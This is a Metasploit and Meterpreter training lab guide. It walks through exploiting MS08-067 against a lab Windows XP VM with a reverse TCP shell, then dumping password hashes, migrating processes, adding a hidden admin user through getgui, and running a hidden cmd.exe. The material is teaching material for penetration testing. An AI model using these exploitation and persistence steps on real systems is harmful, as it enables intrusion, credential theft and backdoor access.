## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.100|kali|password|

For VPN access steps see the Rules section.

## **MSFCONSOLE**

Metasploit is a framework for running a set of tools and plugins that can assist us in attacking systems. The msfconsole is the standard and most common way of interacting with the Metasploit Framework. It can be launched with the msfconsole command

```
root@kali:~# msfconsole 
```

The first command we will execute inside this msfconsole is **help**, which lists the various commands available to us while we are in the msfconsole interface. Most of these commands will allow us to load and use Metasploit modules as well as configure their parameters and options. Let us execute the command now  
  

```
msf6 > help

Core Commands
=============

    Command       Description
    -------       -----------
    ?             Help menu
    banner        Display an awesome metasploit banner
    cd            Change the current working directory
    color         Toggle color
    connect       Communicate with a host
    debug         Display information useful for debugging
    exit          Exit the console
    features      Display the list of not yet released features that can be opted in to
    get           Gets the value of a context-specific variable
    getg          Gets the value of a global variable
    grep          Grep the output of another command
    help          Help menu
    history       Show command history
    load          Load a framework plugin
    quit          Exit the console
    repeat        Repeat a list of commands
    route         Route traffic through a session
    save          Saves the active datastores
    sessions      Dump session listings and display information about sessions
    set           Sets a context-specific variable to a value
    setg          Sets a global variable to a value
    sleep         Do nothing for the specified number of seconds
    spool         Write console output into a file as well the screen
    ...
```

One of the most important commands is the show command which lets us view the various modules of a given type or all modules. It can be used to identify, for example, the options or payloads that are available for a specific exploit you wish to execute.

Running the show command without any arguments will result in displaying all the modules available inside the framework which are basically divided into these fundamental types:

- Encoders
    
- NOP Generators
    
- Exploits
    
- Payloads
    
- Auxiliary
    
- plugins
    
- post
    
- options
    

We can also use the show command to list specific items of a category or of the module we have currently loaded. For example, if we wish to list all of the available exploits in metasploit we could execute the command below:

```
msf6 > show exploits
                                                                                                                                                                                                                                            
Exploits                                                                                                                                                                                                                                    
========                                                                                                                                                                                                                                    
                                                                                                                                                                                                                                            
   #     Name                                                                               Disclosure Date  Rank       Check  Description                                                                                                  
   -     ----                                                                               ---------------  ----       -----  -----------                                                                                                  
   0     exploit/aix/local/ibstat_path                                                      2013-09-24       excellent  Yes    ibstat $PATH Privilege Escalation                                                                            
   1     exploit/aix/local/xorg_x11_server                                                  2018-10-25       great      Yes    Xorg X11 Server Local Privilege Escalation                                                                   
   2     exploit/aix/rpc_cmsd_opcode21                                                      2009-10-07       great      No     AIX Calendar Manager Service Daemon (rpc.cmsd) Opcode 21 Buffer Overflow                                     
   3     exploit/aix/rpc_ttdbserverd_realpath                                               2009-06-17       great      No     ToolTalk rpc.ttdbserverd _tt_internal_realpath Buffer Overflow (AIX)                                         
   4     exploit/android/adb/adb_server_exec                                                2016-01-01       excellent  Yes    Android ADB Debug Server Remote Payload Execution  
   ...
```

Another useful command is the search console command. It allows us to search for particular modules within the MSF. This can assist us when looking for available exploits for a given vulnerability or service.

For example, to search for all vulnerabilities that have to do with the smb protocol services we execute the following command:  
  

```
msf6 > search type:exploit smb
```

Alternatively, we can search by specifying the vulnerability identification number as listed in Nmap or Nessus or OpenVAS. Try the following command:

```
msf5 > search ms08-067
```

As you can see from the exploit output above, Metasploit exploits also come with a Rank field. This particular exploit is ranked as *great*. Each rank field is assigned based on the reliability and chance of success when targeting it against a vulnerable system or service.

Many of these exploits require guessing information about the target. Since most system brands and versions are roughly similar, the information needed remains the same across different deployments. Sometimes, however, the exploit might need to do some additional guessing or the system might be slightly different from the original one.

Therefore, an exploit might not succeed.

The next command, **use** lets us select a particular module. For example, if we would like to select the exploit windows/smb/ms08_067_netapi which we just located, we would use the following command to load it:  
  

```
msf6 > use exploit/windows/smb/ms08_067_netapi
```

After executing the command we will see a change in the console prompt which would reflect the module we have just selected/loaded.

```
msf6 exploit(windows/smb/ms08_067_netapi) >
```

To view detailed information about any particular module in the MSF we can use the info command. Below is an example:

```
msf6 exploit(windows/smb/ms08_067_netapi) > info

       Name: MS08-067 Microsoft Server Service Relative Path Stack Corruption
     Module: exploit/windows/smb/ms08_067_netapi
   Platform: Windows
       Arch:
 Privileged: Yes
    License: Metasploit Framework License (BSD)
       Rank: Great
  Disclosed: 2008-10-28

Provided by:
  hdm <x@hdm.io>
  Brett Moore <brett.moore@insomniasec.com>
  frank2 <frank2@dc949.org>
  jduck <jduck@metasploit.com>

Available targets:
  Id  Name
  --  ----
  0   Automatic Targeting
  1   Windows 2000 Universal
  2   Windows XP SP0/SP1 Universal
  3   Windows 2003 SP0 Universal
  ...
```

This command will show all the information regarding the exploit module windows/smb/ms08_067_netapi which typically consists of the following:

- Name
    
- Available Targets
    
- Basic Options
    
- Payload information
    
- Description (Text)
    
- References (CVE / BugTraq)
    

In the same way, we can use the **info** command against any of the available modules such as auxiliary, payload, etc. to obtain information about them.  
  

Every exploit comes with a number of options that must be set before the exploit can be used. To list the options necessary for this exploit we can use the command show options

```
msf6 exploit(windows/smb/ms08_067_netapi) > show options

Module options (exploit/windows/smb/ms08_067_netapi):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   RHOSTS                    yes       The target address range or CIDR identifier
   RPORT    445              yes       The SMB service port (TCP)
   SMBPIPE  BROWSER          yes       The pipe name to use (BROWSER, SRVSVC)


Exploit target:

   Id  Name
   --  ----
   0   Automatic Targeting
```

From the above example, we see the variable RHOST which holds the IP address of the Remote system against which this exploit module will be run. The RHOSTS variable has no assigned value but is required and we must therefore set its value. For this example we will make use of the Windows Client Machine system located within the Lab network. The command below shows how to set the value of the RHOSTS variable:  
  

```
msf6 exploit(windows/smb/ms08_067_netapi) > set RHOSTS 192.168.125.120
RHOSTS => 192.168.125.120
```

The PAYLOAD variable is an important one as it needs to be set before we can use the exploit module. The PAYLOAD can also be set via the set command as shown earlier. First, we need to list the available payloads as different payloads are available depending on the exploit selected. To do this we issue the following command:

```
msf6 exploit(windows/smb/ms08_067_netapi) > show payloads
```

Lets assume that we wish to opt for the windows/shell/reverse_tcp payload. We can load this payload using the following command:

```
msf6 exploit(windows/smb/ms08_067_netapi) > set payload windows/shell/reverse_tcp
payload => windows/shell/reverse_tcp
```

Payloads usually contain options themselves, if we execute the show options command again we will get a list of all available options for this exploit and the payload we just loaded.  
  

```
msf6 exploit(windows/smb/ms08_067_netapi) > show options

Module options (exploit/windows/smb/ms08_067_netapi):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   RHOSTS   192.168.125.110  yes       The target address range or CIDR identifier
   RPORT    445              yes       The SMB service port (TCP)
   SMBPIPE  BROWSER          yes       The pipe name to use (BROWSER, SRVSVC)


Payload options (windows/shell/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST                      yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic Targeting
```

For the reverse_tcp payload the lhost options needs to be specified, in this case we'll set it to our kali machine IP.

```
msf6 exploit(windows/smb/ms08_067_netapi) > set LHOST 192.168.125.100
LHOST => 192.168.125.100
```

For the purposes of this scenario, the vulnerability that we are exploiting would eventually result in crashing the vulnerable service (**This is very likely to happen, therefore reboot the machine when it happens**). This means that eventually the payload we execute on the target system will fail to maintain its execution capabilities since the parent service (computer thread actually) which we will be executing under will die.

The best way to avoid this is to alter the EXITFUNC of the payload. This option dictates how the payload will pass execution back to the original code. To avoid having any problems, it is best that we create a new process (a completely new running program) where the payload will run under. To do this we execute the following command:  
  

```
msf5 exploit(windows/smb/ms08_067_netapi) > set EXITFUNC process
EXITFUNC => process
```

Next, we need to select the target system that we are attacking. It is worth noting that although the automatic detection option can identify the system, it is sometimes better that we set it up manually with the information we collected during our information gathering phase. To view the available targets of this exploit we can type the following command:  
  

```
msf5 exploit(windows/smb/ms08_067_netapi) > show targets

Exploit targets:

   Id  Name
   --  ----
   0   Automatic Targeting
   1   Windows 2000 Universal
   2   Windows XP SP0/SP1 Universal
   3   Windows 2003 SP0 Universal
   4   Windows XP SP2 English (AlwaysOn NX)
   5   Windows XP SP2 English (NX)
   6   Windows XP SP3 English (AlwaysOn NX)
   7   Windows XP SP3 English (NX)
   8   Windows XP SP2 Arabic (NX)
   9   Windows XP SP2 Chinese - Traditional / Taiwan (NX)
   10  Windows XP SP2 Chinese - Simplified (NX)
   11  Windows XP SP2 Chinese - Traditional (NX)
   12  Windows XP SP2 Czech (NX)
   ...
```

During our information gathering and scanning phase, we identified the system as a Windows XP SP3 machine. There are two versions that match that description here. The SP3 English (AlwaysOn NX) and (NX) targets. The NX abbreviation stands for No Execute and is a security control put in place to prevent this type of exploits from executing code at memory locations that are not supposed to execute code such as the location we are executing the payload at (however the exploit can take care of that). Our target system is numbered number 7 in the list. To select the target we just set the option to number 7 as shown below:  
  

```
msf5 exploit(windows/smb/ms08_067_netapi) > set target 7
target => 7
```

Finally, to trigger the exploit and attempt to compromise the target system we execute the **exploit** command. The output of this command should be similar to the one below:

```
msf6 exploit(windows/smb/ms08_067_netapi) > exploit

[*] Started reverse TCP handler on 192.168.125.100:4444 
[*] 192.168.125.120:445 - Attempting to trigger the vulnerability...
[*] Encoded stage with x86/shikata_ga_nai
[*] Sending encoded stage (267 bytes) to 192.168.125.120
[*] Command shell session 1 opened (192.168.125.100:4444 -> 192.168.125.120:1033 ) at 2022-07-21 09:22:02 -0400


Shell Banner:
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.

C:\WINDOWS\system32>
-----
          

C:\WINDOWS\system32>systeminfo
systeminfo

Host Name:                 USER-PC
OS Name:                   Microsoft Windows XP Professional
OS Version:                5.1.2600 Service Pack 3 Build 2600
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Workstation
OS Build Type:             Uniprocessor Free
Registered Owner:          user
Registered Organization:   
Product ID:                55274-643-7213323-23729
Original Install Date:     28/01/2016, 08:03:48
System Up Time:            0 Days, 1 Hours, 34 Minutes, 24 Seconds
System Manufacturer:       OpenStack Foundation
System Model:              OpenStack Nova
System type:               X86-based PC
Processor(s):              1 Processor(s) Installed.
                           [01]: x86 Family 23 Model 49 Stepping 0 AuthenticAMD ~2495 Mhz
BIOS Version:              BOCHS  - 1
Windows Directory:         C:\WINDOWS
System Directory:          C:\WINDOWS\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (GMT) Greenwich Mean Time : Dublin, Edinburgh, Lisbon, London
Total Physical Memory:     511 MB
Available Physical Memory: 400 MB
Virtual Memory: Max Size:  2,048 MB
Virtual Memory: Available: 2,009 MB
Virtual Memory: In Use:    39 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 1 Hotfix(s) Installed.
                           [01]: Q147222
NetWork Card(s):           1 NIC(s) Installed.
                           [01]: Red Hat VirtIO Ethernet Adapter
                                 Connection Name: Local Area Connection
                                 DHCP Enabled:    Yes
                                 DHCP Server:     192.168.125.2
                                 IP address(es)
                                 [01]: 192.168.125.120

C:\WINDOWS\system32>

C:\WINDOWS\system32>background

Background session 1? [y/N]  y
msf6 exploit(windows/smb/ms08_067_netapi) >
```

Before moving to the next section, let's background the existing session.

## **METERPRETER**

Meterpreter is probably the most advanced post-exploitation tool, which interfaces perfectly with Metasploit. Meterpreter allows for post-exploitation modules to be written and executed directly within the memory of running processes on the exploited system. As Colin Ames(a developer for metasploit) says ..a shell is only the beginning.  
  

We can execute Meterpreter on a target machine by either setting it as a Payload in Metasploit or by infecting a malicious file or document then tricking the user to run it. Above, we've seen how we can run an exploit to gain a reverse Windows shell on the remote machine. Let us load up Metasploit again.

```
msf5 exploit(windows/smb/ms08_067_netapi) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
```

Once the exploit is triggered you should see the following meterpreter command prompt being displayed on your screen  
  

```
msf6 exploit(windows/smb/ms08_067_netapi) > run

[*] Started reverse TCP handler on 192.168.125.100:4444 
[*] 192.168.125.120:445 - Attempting to trigger the vulnerability...
[*] Sending stage (175174 bytes) to 192.168.125.120
[*] Meterpreter session 2 opened (192.168.125.100:4444 -> 192.168.125.120:1035 ) at 2022-07-21 09:24:10 -0400

meterpreter >
```

To view the available options and commands you can use with Meterpreter, use the help command.

```
meterpreter > help
Core Commands
=============
    Command                   Description
    -------                   -----------
    ?                         Help menu
    background                Backgrounds the current session
    bgkill                    Kills a background meterpreter script
    bglist                    Lists running background scripts
```

Another useful command that you may execute is the hashdump command. This command would access the SAM file and provide us with the credentials of the local user accounts in this system. When executing this command we will get an output similar to the one below:  
  

```
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
HelpAssistant:1000:36224eded238a0e373eced46b675c9ab:d5492bcc57ddc5660c70b4a0464c8eb9:::
SUPPORT_388945a0:1002:aad3b435b51404eeaad3b435b51404ee:ca378aa5ebb308225721c7044742275e:::
user:1003:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

To retrieve details about the version and system information of the target system, execute the sysinfo command as shown below:  
  

```
meterpreter > sysinfo
Computer        : USER-PC
OS              : Windows XP (Build 2600, Service Pack 3).
Architecture    : x86
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x86/win32
```

We may also list all running processes on the target system by executing the ps command which tells meterpreter to internally retrieve the processes.

```
meterpreter > ps
Process List
============
 PID   PPID  Name              Arch  Session  User                          Path
 ---   ----  ----              ----  -------  ----                          ----
 0     0     [System Process]
 4     0     System            x86   0        NT AUTHORITY\SYSTEM
 328   4     smss.exe          x86   0        NT AUTHORITY\SYSTEM           \SystemRoot\System32\smss.exe
 592   328   csrss.exe         x86   0        NT AUTHORITY\SYSTEM           \??\C:\WINDOWS\system32\csrss.exe
 616   328   winlogon.exe      x86   0        NT AUTHORITY\SYSTEM           \??\C:\WINDOWS\system32\winlogon.exe
 636   660   alg.exe           x86   0        NT AUTHORITY\LOCAL SERVICE    C:\WINDOWS\System32\alg.exe
 660   616   services.exe      x86   0        NT AUTHORITY\SYSTEM           C:\WINDOWS\system32\services.exe
 672   616   lsass.exe         x86   0        NT AUTHORITY\SYSTEM           C:\WINDOWS\system32\lsass.exe
 832   660   svchost.exe       x86   0        NT AUTHORITY\SYSTEM           C:\WINDOWS\system32\svchost.exe
 928   660   svchost.exe       x86   0        NT AUTHORITY\NETWORK SERVICE  C:\WINDOWS\system32\svchost.exe
 1020  660   svchost.exe       x86   0        NT AUTHORITY\SYSTEM           C:\WINDOWS\System32\svchost.exe
 1080  660   svchost.exe       x86   0        NT AUTHORITY\NETWORK SERVICE  C:\WINDOWS\system32\svchost.exe
 1092  1020  wscntfy.exe       x86   0        USER-PC\user                  C:\WINDOWS\system32\wscntfy.exe
 1104  660   rundll32.exe      x86   0        USER-PC\user                  C:\WINDOWS\system32\rundll32.exe
 1188  660   svchost.exe       x86   0        NT AUTHORITY\LOCAL SERVICE    C:\WINDOWS\system32\svchost.exe
 1328  1020  wuauclt.exe       x86   0        NT AUTHORITY\SYSTEM           C:\WINDOWS\system32\wuauclt.exe
 1504  1488  explorer.exe      x86   0        USER-PC\user                  C:\WINDOWS\Explorer.EXE
 1572  660   spoolsv.exe       x86   0        NT AUTHORITY\SYSTEM           C:\WINDOWS\system32\spoolsv.exe
 1668  1504  ctfmon.exe        x86   0        USER-PC\user                  C:\WINDOWS\system32\ctfmon.exe
```

Sometimes we may be able to use an exploit for a browser such as Internet Explorer and therefore break into the target machine through the IEXPLORE.exe process. However, such process may crash, hang or be closed by the user. In such cases we may need to migrate meterpreter to a process like explorer.exe which is much more persistent. To do this we use the migrate command with the PID (process id) of the process you want to migrate to. In the example above explorer.exe has the PID 1504. To migrate to explorer we use the following command

```
meterpreter > migrate 1504
[*] Migrating from 1020 to 1504...
[*] Migration completed successfully.
```

To take a screenshot of the attacked system, use the screenshot command

```
meterpreter > screenshot
Screenshot saved to: /home/kali/VzhqLOTL.jpeg
```

You may need to add a user and a password to connect to the machine. There are inbuilt scripts to help you with that too. To run these scripts, you must use the **run** option. To view the scripts we can run, we can open a new terminal window and use the following command.  
  

```
root@kali:~# ls /usr/share/metasploit-framework/scripts/meterpreter
checkvm.rb            get_local_subnets.rb  kitrap0d.rb               persistence.rb        search_dwld.rb
clearlog.rb           get_pidgin_creds.rb   metsvc.rb                 pml_driver_config.rb  srt_webdrive_priv.rb
credcollect.rb        gettelnet.rb          migrate.rb                prefetchtool.rb       uploadexec.rb
domain_list_gen.rb    getvncpw.rb           multicommand.rb           remotewinenum.rb      virtualbox_sysenter_dos.rb
dumplinks.rb          hashdump.rb           multi_console_command.rb  scheduleme.rb         vnc.rb
getcountermeasure.rb  hostsedit.rb          multiscript.rb            schtasksabuse.rb      winbf.rb
get_env.rb            keylogrecorder.rb     netenum.rb                scraper.rb            winenum.rb
getgui.rb             killav.rb             packetrecorder.rb         screen_unlock.rb      wmic.rb
```

We may also type in the run command and hit the TAB keyboard key twice for auto-complete.  
  

The following script enables remote desktop on the remote machine and adds a user **test** with the password **test**

```
meterpreter > run getgui -u test -p test -e
[!] Meterpreter scripts are deprecated. Try post/windows/manage/enable_rdp.
[!] Example: run post/windows/manage/enable_rdp OPTION=value [...]
[*] Windows Remote Desktop Configuration Meterpreter Script by Darkoperator
[*] Carlos Perez carlos_perez@darkoperator.com
[*] Enabling Remote Desktop
[*]     RDP is already enabled
[*] Setting Terminal Services service startup mode
[*]     The Terminal Services service is not set to auto, changing it to auto ...
[*]     Opening port in local firewall if necessary
[*] Setting user account for logon
[*]     Adding User: test with Password: test
[*]     Hiding user from Windows Login screen
[*]     Adding User: test to local group 'Remote Desktop Users'
[*]     Adding User: test to local group 'Administrators'
[*] You can now login with the created user
[*] For cleanup use command: run multi_console_command -r /home/kali/.msf4/logs/scripts/getgui/clean_up__20201022.1208.rc
```

To execute an executable on the attacked machine, you would use the execute option. Below, we have executed a hidden command prompt that will not appear in Task manager, given the process a channel number, and have interacted with the command prompt.  
  

```
meterpreter > execute -H -c -i -f cmd.exe
Process 272 created.
Channel 6 created.
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.
C:\Documents and Settings\user>
```

###   
  
Finally

Answer questions provided